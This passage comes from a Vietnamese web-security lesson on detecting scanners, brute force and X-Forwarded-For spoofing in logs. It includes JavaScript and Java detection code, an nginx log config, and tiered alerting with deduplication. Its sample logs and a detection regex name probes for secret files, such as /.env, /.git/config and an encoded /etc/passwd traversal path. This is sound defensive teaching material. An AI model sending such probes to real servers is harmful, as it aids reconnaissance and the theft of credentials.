Leaky 404 body   : {"error":"ENOENT: no such file or directory, open '/srv/labflow-api/public/.env'"}
Hardened 404 body: {"error":"Not Found","requestId":"scan-0002"}

=== 2. Normal user hits 1 valid route + 2 broken links ===
Detections triggered by normal user (203.0.113.5): 0

=== 3. Automated scanner probes sensitive files, traversal &amp; enumerates paths ===

=== DETECTED SCANNER EVENTS ===
{"severity":"LOW","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.20","path":"/.env","canaryHitsInWindow":1,"requestId":"scan-0002"}
{"severity":"LOW","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.99","path":"/.git/config","canaryHitsInWindow":1,"requestId":"scan-0006"}
{"severity":"MEDIUM","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.99","path":"/wp-login.php","canaryHitsInWindow":2,"requestId":"scan-0007"}
{"severity":"MEDIUM","rule":"SENSITIVE_PATH_CANARY_PROBE","ip":"198.51.100.99","path":"/%2e%2e/%2e%2e/etc/passwd","canaryHitsInWindow":3,"requestId":"scan-0008"}
{"severity":"HIGH","rule":"DIRECTORY_ENUMERATION_BURST","ip":"198.51.100.99","distinct404Paths":8,"requestId":"scan-0013"}</div>

<p>Thấy rõ sự mạch lạc và nhất quán của tín hiệu: người dùng thật bấm vào <code>/favicon.ico</code> và một đường link bài viết cũ tạo ra đúng <strong>0 cảnh báo</strong>; cú chạm lẻ tẻ duy nhất vào <code>/.env</code> từ <code>198.51.100.20</code> chỉ ghi ở mức <code>LOW</code> (đưa vào báo cáo ngày); trong khi <code>198.51.100.99</code> tăng bậc từ <code>LOW</code> (<code>/.git/config</code>) lên <code>MEDIUM</code> khi lặp lại (kể cả mẫu <code>/%2e%2e/%2e%2e/etc/passwd</code> bắt được nhờ kiểm trên <code>req.url</code> thô + giải mã một lần), rồi chạm ngưỡng <code>HIGH DIRECTORY_ENUMERATION_BURST</code> ở đường dẫn 404 khác nhau thứ 8 (dùng <code>=== 8</code> để báo một lần khi vừa chạm ngưỡng — dedup thô; thực tế dùng <code>&gt;=</code> kèm cooldown như Demo 3) — mà không bao giờ lộ đường dẫn nội bộ <code>/srv/labflow-api/public/</code>.</p>

<h3>5. Thiết kế cảnh báo (Alerting) để đội nhỏ thực sự hành động — và chống mệt mỏi cảnh báo</h3>
<p>Quy tắc phát hiện dù thông minh đến mấy cũng trở nên vô dụng nếu mỗi ngày nó bắn 500 tin nhắn vào nhóm Telegram hay Slack của bạn. Nhớ lại vụ Target 2013: hễ lập trình viên bắt đầu bấm "Tắt thông báo" (Mute) kênh cảnh báo thì hệ thống lại quay về trạng thái mù. Thiết kế cảnh báo tốt cho một người tự vận hành VPS hoặc đội backend nhỏ đứng trên <strong>ba trụ cột</strong>:</p>
<ol>
<li><strong>Phân tầng theo mức nghiêm trọng (3 bậc):</strong> Không bao giờ đẩy tiếng ồn bot quét nền ngoài Internet vào cùng kênh gọi bạn dậy lúc 3 giờ sáng.</li>
<li><strong>Gộp trùng kèm thời gian nghỉ (deduplication &amp; cooldown):</strong> Nếu một IP bắn 1.000 lần đăng nhập sai trong hai phút, chỉ gửi <em>một</em> thông báo duy nhất kèm số đếm — không gửi 1.000 tin nhắn — rồi giữ im lặng cho đúng cặp <code>(ruleId, actor)</code> đó trong 5–15 phút trừ khi mức nghiêm trọng tăng vọt.</li>
<li><strong>Tương quan chuỗi thất bại + thành công (event correlation):</strong> Hai mươi lần đăng nhập sai (<code>401</code>) từ một IP nghĩa là kẻ xấu đang <em>gõ cửa</em> (<code>MEDIUM</code>). Nhưng 20 lần <code>401</code> rồi ngay sau đó xuất hiện <strong>một lần <code>200 OK</code></strong> trên đúng tài khoản và IP đó nghĩa là <strong>hắn có thể vừa vào được nhà</strong> (<code>CRITICAL</code> — đánh thức người trực ngay lập tức!).</li>
</ol>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Tầng 1 — LOW (Chỉ ghi log / Báo cáo gộp hằng ngày)</div><div class="lz-nsub">Bot tự động gõ lẻ tẻ vào <code>/.env</code> hoặc <code>/wp-login.php</code> và nhận <code>404</code>. Không bao giờ rung điện thoại; gom số liệu vào bảng tóm tắt cuối ngày.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Tầng 2 — MEDIUM / HIGH (Kênh bảo mật nhóm + Cooldown)</div><div class="lz-nsub">Hành vi dò tìm dai dẳng nhắm vào endpoint <em>thật</em>: rải mật khẩu vào <code>/api/login</code>, chuỗi <code>403</code> dò IDOR từ tài khoản đã đăng nhập, dùng lại token <code>401 SESSION_REVOKED</code>, hoặc đợt quét thư mục. Gửi 1 lần mỗi cửa sổ cooldown kèm <code>requestId</code> mẫu.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Tầng 3 — CRITICAL (Báo động khẩn / Đánh thức người trực)</div><div class="lz-nsub">Dấu hiệu độ tin cậy cao rằng hệ thống đã bị chạm tới: chuỗi <code>401</code> đột ngột chuyển thành <code>200 OK</code>, nâng quyền admin ngoài quy trình, hoặc đột biến xuất dữ liệu hàng loạt. Bỏ qua cooldown và gắn sẵn đường dẫn tới sổ tay xử lý sự cố (<a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3</a>).</div></div></div>
</div>

<p>Mọi cảnh báo gửi tới con người cần đủ <strong>5 trường bắt buộc</strong> để người nhận không mất 10 phút đoán mò: (1) <code>severity</code> + <code>ruleId</code> (mức độ + mã luật), (2) <code>summary</code> ngắn gọn có số liệu, (3) <code>actor</code> (IP tin cậy và/hoặc <code>userId</code>), (4) vài <code>requestIds</code> mẫu để grep log ngay, và (5) <code>nextAction</code> chỉ rõ bước kiểm tra đầu tiên. Chạy Demo 3 để thấy bộ máy gộp trùng, phân kênh và tương quan <code>401 &rarr; 200</code> hoạt động ngay trên máy bạn:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/03-alert-engine-dedup-and-triage.mjs</span>
<span class="tok-comment">// Demo ngoại tuyến: gộp trùng có cooldown, định tuyến theo mức nghiêm trọng,</span>
<span class="tok-comment">// và tương quan chuỗi (nhiều 401 rồi bỗng 200 OK -&gt; báo động CRITICAL chiếm tài khoản).</span>

const COOLDOWN_MS = 300_000; <span class="tok-comment">// 5 phút</span>
const dedupState = new Map(); <span class="tok-comment">// dedupKey -&gt; { lastSentAt, suppressedCount }</span>
const dispatched = [];

function routeChannel(severity) {
  if (severity === 'CRITICAL') return 'urgent_page_oncall';
  if (severity === 'HIGH' || severity === 'MEDIUM') return 'slack_security_alerts';
  return 'daily_digest_log';
}

function emitAlert({ nowMs, severity, ruleId, key, summary, actor, requestIds, nextAction }) {
  const dedupKey = &#96;&#36;{ruleId}:&#36;{key}&#96;;
  const prev = dedupState.get(dedupKey);

  <span class="tok-comment">// Gộp bỏ các cảnh báo trùng lặp trong cửa sổ cooldown (trừ khi nâng mức CRITICAL)</span>
  if (prev &amp;&amp; severity !== 'CRITICAL' &amp;&amp; nowMs - prev.lastSentAt &lt; COOLDOWN_MS) {
    prev.suppressedCount += 1;
    return { sent: false, suppressedCount: prev.suppressedCount };
  }

  const suppressedBefore = prev ? prev.suppressedCount : 0;
  dedupState.set(dedupKey, { lastSentAt: nowMs, suppressedCount: 0 });

  const payload = {
    channel: routeChannel(severity),
    severity,
    ruleId,
    summary,
    actor,
    requestIds,
    suppressedDuplicates: suppressedBefore,
    nextAction,
  };
  dispatched.push(payload);
  return { sent: true, payload };
}

<span class="tok-comment">// Theo dõi số lần 401 gần nhất theo cặp (ip, account) để tương quan với một lần 200 OK đột ngột</span>
const recentFailures = new Map(); <span class="tok-comment">// &#96;&#36;{ip}|&#36;{account}&#96; -&gt; { count, requestIds }</span>

function processAuthEvent(ev) {
  const pair = &#96;&#36;{ev.ip}|&#36;{ev.account}&#96;;
  if (ev.status === 401) {
    const entry = recentFailures.get(pair) || { count: 0, requestIds: [] };
    entry.count += 1;
    if (entry.requestIds.length &lt; 3) entry.requestIds.push(ev.requestId);
    recentFailures.set(pair, entry);

    if (entry.count &gt;= 5) {
      emitAlert({
        nowMs: ev.ts,
        severity: 'MEDIUM',
        ruleId: 'BRUTE_FORCE_ATTEMPT',
        key: pair,
        summary: &#96;&#36;{entry.count} failed logins for &#36;{ev.account} from &#36;{ev.ip}&#96;,
        actor: { ip: ev.ip, account: ev.account },
        requestIds: [...entry.requestIds],
        nextAction: 'Verify rate-limit hit; check if IP targets other accounts (Runbook 9.3).',
      });
    }
    return;
  }

  if (ev.status === 200) {
    const prior = recentFailures.get(pair);
    if (prior &amp;&amp; prior.count &gt;= 5) {
      emitAlert({
        nowMs: ev.ts,
        severity: 'CRITICAL',
        ruleId: 'POSSIBLE_ACCOUNT_TAKEOVER',
        key: pair,
        summary: &#96;Login SUCCEEDED for &#36;{ev.account} from &#36;{ev.ip} right after &#36;{prior.count} failures&#96;,
        actor: { ip: ev.ip, account: ev.account },
        requestIds: [...prior.requestIds, ev.requestId],
        nextAction: 'Revoke sessions immediately (logout-all), notify owner, inspect post-login audit log.',
      });
      recentFailures.delete(pair);
    }
  }
}

<span class="tok-comment">// 1. Nhiễu bot quét nền -&gt; LOW -&gt; chỉ gom vào báo cáo ngày</span>
emitAlert({
  nowMs: 1_000,
  severity: 'LOW',
  ruleId: 'SINGLE_BOT_ENV_PROBE',
  key: '198.51.100.88',
  summary: '1 request to /.env returned 404',
  actor: { ip: '198.51.100.88' },
  requestIds: ['req-0001'],
  nextAction: 'No immediate page; review in daily scanner digest.',
});

<span class="tok-comment">// 2. Mô phỏng 20 lần đăng nhập sai liên tiếp từ IP kẻ xấu vào admin@labflow.demo</span>
const start = 10_000;
for (let i = 1; i &lt;= 20; i++) {
  processAuthEvent({
    ts: start + i * 500,
    ip: '198.51.100.42',
    account: 'admin@labflow.demo',
    status: 401,
    requestId: 'req-' + String(100 + i),
  });
}

<span class="tok-comment">// 3. Tới lần thứ 21, kẻ xấu đoán trúng mật khẩu và nhận HTTP 200 OK!</span>
processAuthEvent({
  ts: start + 25_000,
  ip: '198.51.100.42',
  account: 'admin@labflow.demo',
  status: 200,
  requestId: 'req-121',
});

console.log('Total raw trigger events processed: 22');
console.log('Total alerts actually dispatched  :', dispatched.length);
console.log('Duplicates suppressed for BRUTE_FORCE_ATTEMPT:',
  dedupState.get('BRUTE_FORCE_ATTEMPT:198.51.100.42|admin@labflow.demo').suppressedCount);
console.log('&#92;n=== DISPATCHED ALERTS ===');
for (const item of dispatched) {
  console.log(JSON.stringify(item));
}</code></pre>
<div class="out">Total raw trigger events processed: 22
Total alerts actually dispatched  : 3
Duplicates suppressed for BRUTE_FORCE_ATTEMPT: 15

=== DISPATCHED ALERTS ===
{"channel":"daily_digest_log","severity":"LOW","ruleId":"SINGLE_BOT_ENV_PROBE","summary":"1 request to /.env returned 404","actor":{"ip":"198.51.100.88"},"requestIds":["req-0001"],"suppressedDuplicates":0,"nextAction":"No immediate page; review in daily scanner digest."}
{"channel":"slack_security_alerts","severity":"MEDIUM","ruleId":"BRUTE_FORCE_ATTEMPT","summary":"5 failed logins for admin@labflow.demo from 198.51.100.42","actor":{"ip":"198.51.100.42","account":"admin@labflow.demo"},"requestIds":["req-101","req-102","req-103"],"suppressedDuplicates":0,"nextAction":"Verify rate-limit hit; check if IP targets other accounts (Runbook 9.3)."}
{"channel":"urgent_page_oncall","severity":"CRITICAL","ruleId":"POSSIBLE_ACCOUNT_TAKEOVER","summary":"Login SUCCEEDED for admin@labflow.demo from 198.51.100.42 right after 20 failures","actor":{"ip":"198.51.100.42","account":"admin@labflow.demo"},"requestIds":["req-101","req-102","req-103","req-121"],"suppressedDuplicates":0,"nextAction":"Revoke sessions immediately (logout-all), notify owner, inspect post-login audit log."}</div>

<p>Thay vì 22 tin nhắn dồn dập, bộ máy chỉ bắn ra đúng <strong>3 cảnh báo sắc nét vào đúng 3 kênh</strong>: 1 mục lặng lẽ trong báo cáo ngày, 1 cảnh báo brute force cho kênh nhóm (tự chặn bớt 15 bản trùng lặp trong thời gian cooldown), và 1 báo động khẩn <code>CRITICAL</code> ngay khoảnh khắc kẻ xấu đăng nhập lọt sau 20 lần thất bại.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — đổ nguyên header HTTP hoặc body request vào tin nhắn cảnh báo Slack/Telegram.</strong> Khi tự viết webhook bắn cảnh báo sang Telegram hay Discord trên VPS, không ít lập trình viên tiện tay nhét cả <code>req.headers</code> hay <code>req.body</code> vào tin nhắn "để debug cho nhanh". Làm vậy tức là biến luôn lịch sử phòng chat thành chỗ rò rỉ token <code>Authorization: Bearer ...</code>, cookie phiên và mật khẩu người dùng vừa gõ (phá hỏng sạch kỷ luật ở <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a>). Tin nhắn cảnh báo qua chat <em>chỉ được chứa siêu dữ liệu (metadata)</em>: mã luật, IP tin cậy, mẫu đường dẫn, số đếm và danh sách <code>requestId</code>.</p></div>

<h4>Áp ngay lên VPS thật: phân tích log JSON của nginx &amp; bắt kẻ giả mạo header</h4>
<p>Trên VPS chạy production với <code>nginx</code> đứng trước Next.js và Express, lớp quan sát đầu tiên chính là <strong>nginx access log</strong>. Chỉ cần cấu hình nginx xuất log dạng JSON (dùng <code>escape=json</code>) và ghi <code>&#36;remote_addr</code> (IP kết nối TCP thật), <code>&#36;http_x_forwarded_for</code> (chuỗi client tự gửi lên) cùng <code>&#36;request_uri</code> (giữ nguyên chuỗi đường dẫn gốc chưa chuẩn hoá như <code>../</code> hay <code>%2e%2e</code>, khác với <code>&#36;uri</code> đã chuẩn hoá), bạn vừa phát hiện được tấn công vừa tóm luôn kẻ đang cố giả mạo IP — kể cả với những đường dẫn nginx đã chặn trước khi chạm tới Express. Đoạn cấu hình dưới đây minh hoạ cách bật trên VPS thật (đoạn này không chạy trong bài; Demo 4 ngay bên dưới phân tích chính xác định dạng log JSON này ngoại tuyến):</p>

<pre><code class="language-nginx"><span class="tok-comment"># /etc/nginx/conf.d/security-log.conf (cấu hình minh hoạ trên VPS, không chạy trực tiếp ở đây)</span>
log_format json_security escape=json
  '{"ts":"&#36;time_iso8601",'
  '"remote_addr":"&#36;remote_addr",'
  '"xff":"&#36;http_x_forwarded_for",'
  '"method":"&#36;request_method",'
  '"uri":"&#36;uri",'
  '"raw_uri":"&#36;request_uri",'
  '"status":&#36;status,'
  '"req_id":"&#36;request_id"}';

access_log /var/log/nginx/security_access.json json_security;

<span class="tok-comment"># Nếu VPS đứng sau Cloudflare/CDN, mở chú thích và cập nhật đúng các dải IP chính thức của CDN:</span>
<span class="tok-comment"># set_real_ip_from 173.245.48.0/20;  # ...toàn bộ dải IPv4/IPv6 công bố của Cloudflare</span>
<span class="tok-comment"># real_ip_header CF-Connecting-IP;</span>

<span class="tok-comment"># Ghi đè X-Forwarded-For bằng &#36;remote_addr để Express app.set('trust proxy', 1) không bị</span>
<span class="tok-comment"># đánh lừa bởi X-Forwarded-For giả của client (Express KHÔNG đọc X-Real-IP!).</span>
<span class="tok-comment"># (Hoặc dùng &#36;proxy_add_x_forwarded_for cùng trust proxy = 1, hoặc tắt trust proxy</span>
<span class="tok-comment"># và đọc thẳng req.headers['x-real-ip'], đồng thời khoá truy cập công khai vào cổng 4000.)</span>
location /api/ {
  proxy_set_header X-Real-IP &#36;remote_addr;
  proxy_set_header X-Forwarded-For &#36;remote_addr;
  proxy_set_header X-Request-Id &#36;request_id;
  proxy_pass http://127.0.0.1:4000;
}</code></pre>

<div class="callout warn"><strong>Khi triển khai sau Cloudflare hoặc CDN (rất phổ biến ở đồ án SWP391 &amp; OJT):</strong> Lúc đó kết nối TCP tới nginx xuất phát từ máy chủ biên của Cloudflare nên <code>&#36;remote_addr</code> chính là IP của Cloudflare — nếu gom trực tiếp theo <code>remote_addr</code> thì toàn bộ người dùng thật sẽ bị dồn chung một giỏ! Cách xử lý chuẩn là bật <code>ngx_http_realip_module</code> (<code>set_real_ip_from &lt;dải IP của CDN&gt;;</code> và <code>real_ip_header CF-Connecting-IP;</code>), kèm khoá tường lửa cổng 80/443 chỉ nhận lưu lượng từ dải IP CDN. Khi đó nginx chỉ tin header <code>CF-Connecting-IP</code> nếu kết nối thật sự đến từ dải IP của CDN và tự động thay <code>&#36;remote_addr</code> bằng IP khách thật cho cả log lẫn header chuyển tiếp.</div>

<p>Bây giờ hãy chạy Demo 4 để phân tích một lô log JSON giống hệt định dạng nginx ở trên — tự động phát hiện 1 IP tấn công <code>401</code> đang cố giả mạo 5 IP giả trong <code>X-Forwarded-For</code>, 1 bot quét đường dẫn nhạy cảm, và 1 người dùng đã đăng nhập liên tục dính <code>403</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/04-nginx-log-analyzer.mjs</span>
<span class="tok-comment">// Script ngoại tuyến phân tích access log JSON của nginx trên VPS.</span>
<span class="tok-comment">// Phát hiện: (1) tăng vọt 401/403, (2) bot quét đường dẫn, (3) giả mạo header X-Forwarded-For.</span>

const SAMPLE_NGINX_JSON_LOGS = [
  <span class="tok-comment">// Lưu lượng sinh viên bình thường</span>
  '{"ts":"2026-12-01T02:00:01Z","remote_addr":"203.0.113.15","xff":"-","method":"GET","uri":"/courses/web-security","status":200,"req_id":"nx-01"}',
  '{"ts":"2026-12-01T02:00:02Z","remote_addr":"203.0.113.15","xff":"-","method":"POST","uri":"/api/login","status":200,"req_id":"nx-02"}',
  <span class="tok-comment">// Kẻ xấu A: cố giả mạo X-Forwarded-For bằng nhiều IP giả khi dò /api/login</span>
  '{"ts":"2026-12-01T02:01:01Z","remote_addr":"198.51.100.50","xff":"1.1.1.1","method":"POST","uri":"/api/login","status":401,"req_id":"nx-03"}',
  '{"ts":"2026-12-01T02:01:02Z","remote_addr":"198.51.100.50","xff":"2.2.2.2","method":"POST","uri":"/api/login","status":401,"req_id":"nx-04"}',
  '{"ts":"2026-12-01T02:01:03Z","remote_addr":"198.51.100.50","xff":"3.3.3.3","method":"POST","uri":"/api/login","status":401,"req_id":"nx-05"}',
  '{"ts":"2026-12-01T02:01:04Z","remote_addr":"198.51.100.50","xff":"4.4.4.4","method":"POST","uri":"/api/login","status":401,"req_id":"nx-06"}',
  '{"ts":"2026-12-01T02:01:05Z","remote_addr":"198.51.100.50","xff":"5.5.5.5","method":"POST","uri":"/api/login","status":401,"req_id":"nx-07"}',
  <span class="tok-comment">// Kẻ xấu B: bot ngoài Internet quét các tệp nhạy cảm</span>
  '{"ts":"2026-12-01T02:02:01Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/.env","status":404,"req_id":"nx-08"}',
  '{"ts":"2026-12-01T02:02:01Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/.git/config","status":404,"req_id":"nx-09"}',
  '{"ts":"2026-12-01T02:02:02Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/wp-login.php","status":404,"req_id":"nx-10"}',
  '{"ts":"2026-12-01T02:02:02Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/phpmyadmin/index.php","status":404,"req_id":"nx-11"}',
  '{"ts":"2026-12-01T02:02:03Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/actuator/env","status":404,"req_id":"nx-12"}',
  <span class="tok-comment">// Kẻ xấu C: user đã đăng nhập liên tục bị 403 trên tuyến upload và admin</span>
  '{"ts":"2026-12-01T02:03:01Z","remote_addr":"203.0.113.90","xff":"-","method":"POST","uri":"/api/upload/complete","status":403,"req_id":"nx-13"}',
  '{"ts":"2026-12-01T02:03:02Z","remote_addr":"203.0.113.90","xff":"-","method":"POST","uri":"/api/upload/complete","status":403,"req_id":"nx-14"}',
  '{"ts":"2026-12-01T02:03:03Z","remote_addr":"203.0.113.90","xff":"-","method":"GET","uri":"/api/admin/export","status":403,"req_id":"nx-15"}',
  '{"ts":"2026-12-01T02:03:04Z","remote_addr":"203.0.113.90","xff":"-","method":"GET","uri":"/api/admin/users","status":403,"req_id":"nx-16"}',
];

const SENSITIVE_RE = /^&#92;/(&#92;.env|&#92;.git|wp-login|phpmyadmin|actuator)/i;
const statsByIp = new Map();

for (const line of SAMPLE_NGINX_JSON_LOGS) {
  const row = JSON.parse(line);
  <span class="tok-comment">// Luôn gom theo remote_addr thật ở lớp biên, KHÔNG tin xff do client gửi!</span>
  <span class="tok-comment">// Nếu đứng sau Cloudflare/CDN, cấu hình ngx_http_realip_module trước để remote_addr là IP khách thật.</span>
  const ip = row.remote_addr;
  if (!statsByIp.has(ip)) {
    statsByIp.set(ip, {
      total: 0,
      c401: 0,
      c403: 0,
      paths404: new Set(),
      sensitiveHits: [],
      distinctXff: new Set(),
      reqIds: [],
    });
  }
  const s = statsByIp.get(ip);
  s.total += 1;
  if (row.status === 401) s.c401 += 1;
  if (row.status === 403) s.c403 += 1;
  if (row.status === 404) s.paths404.add(row.uri);
  if (SENSITIVE_RE.test(row.uri)) s.sensitiveHits.push(row.uri);
  if (row.xff &amp;&amp; row.xff !== '-') s.distinctXff.add(row.xff);
  if (s.reqIds.length &lt; 3) s.reqIds.push(row.req_id);
}

console.log('=== NGINX LOG TRIAGE REPORT ===');
for (const [ip, s] of statsByIp.entries()) {
  const findings = [];
  if (s.c401 &gt;= 5) findings.push(&#96;401_SPIKE(&#36;{s.c401})&#96;);
  if (s.c403 &gt;= 4) findings.push(&#96;403_AUTHZ_PROBING(&#36;{s.c403})&#96;);
  if (s.sensitiveHits.length &gt;= 2 || s.paths404.size &gt;= 5) {
    findings.push(&#96;PATH_SCANNER(404=&#36;{s.paths404.size}, sensitive=&#36;{s.sensitiveHits.length})&#96;);
  }
  if (s.distinctXff.size &gt;= 3) {
    findings.push(&#96;XFF_SPOOFING_ATTEMPT(fake_ips=&#36;{s.distinctXff.size})&#96;);
  }
  const status = findings.length ? findings.join(' + ') : 'CLEAN';
  console.log(&#96;IP &#36;{ip} | total=&#36;{s.total} | 401=&#36;{s.c401} | 403=&#36;{s.c403} | 404=&#36;{s.paths404.size} -&gt; &#36;{status}&#96;);
  if (findings.length) {
    console.log(&#96;   sample req_ids: &#36;{s.reqIds.join(', ')}&#96;);
  }
}</code></pre>
<div class="out">=== NGINX LOG TRIAGE REPORT ===
IP 203.0.113.15 | total=2 | 401=0 | 403=0 | 404=0 -&gt; CLEAN
IP 198.51.100.50 | total=5 | 401=5 | 403=0 | 404=0 -&gt; 401_SPIKE(5) + XFF_SPOOFING_ATTEMPT(fake_ips=5)
   sample req_ids: nx-03, nx-04, nx-05
IP 192.0.2.88 | total=5 | 401=0 | 403=0 | 404=5 -&gt; PATH_SCANNER(404=5, sensitive=5)
   sample req_ids: nx-08, nx-09, nx-10
IP 203.0.113.90 | total=4 | 401=0 | 403=4 | 404=0 -&gt; 403_AUTHZ_PROBING(4)
   sample req_ids: nx-13, nx-14, nx-15</div>

<p>Nhìn dòng số 3 của kết quả: nhờ gom theo <code>remote_addr</code> thật ở lớp biên thay vì tin header <code>xff</code> do khách tự bịa, script vừa bắt được <code>401_SPIKE(5)</code> vừa chỉ mặt luôn hành vi <code>XFF_SPOOFING_ATTEMPT(fake_ips=5)</code> — dấu hiệu đặc trưng của công cụ tấn công tự động đang cố lách bộ giới hạn tốc độ theo IP.</p>

<h3>6. Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead>
<tr><th>Cách làm CHƯA ĐỦ (vá nhầm hay gặp)</th><th>Cách làm ĐÚNG (phát hiện thật)</th></tr>
</thead>
<tbody>
<tr><td>Ghi <code>console.log</code> ra terminal rồi chỉ mở log xem khi khách nhắn tin báo lỗi.</td><td>Ghi log JSON có cấu trúc kèm <code>requestId</code> và chạy quy tắc cửa sổ trượt + cảnh báo phân tầng tự động.</td></tr>
<tr><td>Đặt cảnh báo theo tổng số <code>404</code> thô trên toàn trang web.</td><td>Đếm số đường dẫn <code>404</code> <strong>khác nhau</strong> theo từng IP trong cửa sổ trượt, kết hợp luật bẫy mồi nhạy cảm (<code>/.env</code>, <code>/.git/config</code>, <code>/actuator/env</code>).</td></tr>
<tr><td>Chỉ đếm số lần đăng nhập sai theo từng tài khoản (<code>email</code>).</td><td>Đếm đồng thời nhiều trục: theo cặp <code>(ip, account)</code> (brute force), số tài khoản khác nhau theo IP (password spraying), tỉ lệ <code>401</code> thất bại cao &amp; tổng <code>401</code> phân tán toàn hệ thống (credential stuffing / botnet), và số đường dẫn <code>403</code> khác nhau theo user (IDOR).</td></tr>
<tr><td>Đọc <code>req.socket.remoteAddress</code> sau nginx, tin mù quáng <code>X-Forwarded-For</code> từ client, hoặc chỉ đặt <code>X-Real-IP</code> khi dùng Express <code>trust proxy</code>.</td><td>Ghi đè <code>X-Forwarded-For &#36;remote_addr</code> (hoặc dùng <code>&#36;proxy_add_x_forwarded_for</code> + <code>trust proxy = 1</code>), hoặc tắt <code>trust proxy</code> và đọc thẳng <code>X-Real-IP</code>; khoá cổng app khỏi truy cập trực tiếp, và bật <code>ngx_http_realip_module</code> khi đứng sau Cloudflare/CDN.</td></tr>
<tr><td>Bắn tin nhắn Telegram/Slack cho từng request <code>401</code> hoặc <code>404</code> đơn lẻ.</td><td>Chia 3 tầng nghiêm trọng (báo cáo ngày / kênh nhóm / báo động khẩn) kết hợp gộp trùng và cooldown để 1.000 request chỉ thành 1 cảnh báo gọn.</td></tr>
<tr><td>Chỉ cảnh báo các lần thất bại (<code>401</code>/<code>403</code>) mà bỏ qua chuyện xảy ra ngay sau đó.</td><td>Tương quan chuỗi <code>401</code> liên tiếp với một lần <code>200 OK</code> ngay sau đó của cùng IP/tài khoản — nâng ngay lên mức <code>CRITICAL</code> nghi ngờ chiếm tài khoản.</td></tr>
</tbody>
</table>

<h3>7. Bên Spring Boot / Java thì sao? &amp; các biến thể nâng cao</h3>
<p>Nếu bạn làm việc với <a href="/courses/spring-boot">Spring Boot</a> khi đi thực tập OJT hoặc trong dự án doanh nghiệp, bạn không cần rải code đếm thủ công ở từng controller. Spring Security phát ra các sự kiện có kiểu rõ ràng — <code>AuthenticationFailureBadCredentialsEvent</code>, <code>AuthenticationSuccessEvent</code> và <code>AuthorizationDeniedEvent</code> — để bạn lắng nghe tập trung tại một chỗ rồi đẩy thành chỉ số <strong>Micrometer</strong> qua Spring Boot Actuator (<code>/actuator/prometheus</code>) cho Prometheus và Alertmanager. <strong>Điều kiện bắt buộc trong Spring Security 6:</strong> sự kiện xác thực thất bại được phát mặc định, nhưng <code>AuthorizationDeniedEvent</code> thì <em>không</em> — nó chỉ được publish khi bạn khai báo bean <code>AuthorizationEventPublisher</code> (<code>SpringAuthorizationEventPublisher</code>); nếu thiếu bean này, <code>onAuthorizationDenied</code> sẽ không bao giờ chạy và bộ đếm <code>security.authz.denied</code> mãi mãi bằng <code>0</code>!</p>
<p>Ghi chú cú pháp Java nhanh trước khi đọc đoạn mã: <code>@Configuration</code> / <code>@Bean</code> đăng ký bean <code>SpringAuthorizationEventPublisher</code> lúc khởi động để Spring Security thực sự phát <code>AuthorizationDeniedEvent</code>, <code>@Component</code> đăng ký lớp lắng nghe, còn <code>@EventListener</code> gắn trên phương thức sẽ tự động chạy mỗi khi sự kiện bảo mật khớp kiểu được phát ra. (Đoạn này không chạy trong bài; nó thực hiện hành vi đếm 401/403 tương đương với Demo 1 ở trên.)</p>

<pre><code class="language-java"><span class="tok-comment">// SecurityDetectionListener.java (minh hoạ Spring Boot 3 / Security 6, không chạy trong bài)</span>
import io.micrometer.core.instrument.MeterRegistry;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.context.ApplicationEventPublisher;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.context.event.EventListener;
import org.springframework.security.authentication.event.AuthenticationFailureBadCredentialsEvent;
import org.springframework.security.authorization.AuthorizationEventPublisher;
import org.springframework.security.authorization.SpringAuthorizationEventPublisher;
import org.springframework.security.authorization.event.AuthorizationDeniedEvent;
import org.springframework.stereotype.Component;

@Configuration
class SecurityEventPublisherConfig {
    <span class="tok-comment">// BẮT BUỘC trong Spring Security 6: thiếu bean này thì AuthorizationDeniedEvent sẽ không bao giờ được phát!</span>
    @Bean
    AuthorizationEventPublisher authorizationEventPublisher(ApplicationEventPublisher publisher) {
        return new SpringAuthorizationEventPublisher(publisher);
    }
}

@Component
public class SecurityDetectionListener {
    private static final Logger log = LoggerFactory.getLogger(SecurityDetectionListener.class);
    private final MeterRegistry metrics;

    public SecurityDetectionListener(MeterRegistry metrics) {
        this.metrics = metrics;
    }

    @EventListener
    public void onBadCredentials(AuthenticationFailureBadCredentialsEvent event) {
        metrics.counter("security.auth.failures", "reason", "bad_credentials").increment();
        <span class="tok-comment">// Chỉ log định danh tài khoản — TUYỆT ĐỐI KHÔNG log event.getAuthentication().getCredentials()!</span>
        log.warn("auth_failure principal={} reason=bad_credentials", event.getAuthentication().getName());
    }

    @EventListener
    public void onAuthorizationDenied(AuthorizationDeniedEvent&lt;?&gt; event) {
        metrics.counter("security.authz.denied").increment();
        String user = event.getAuthentication().get().getName();
        log.warn("authz_denied principal={} decision=denied", user);
    }
}</code></pre>

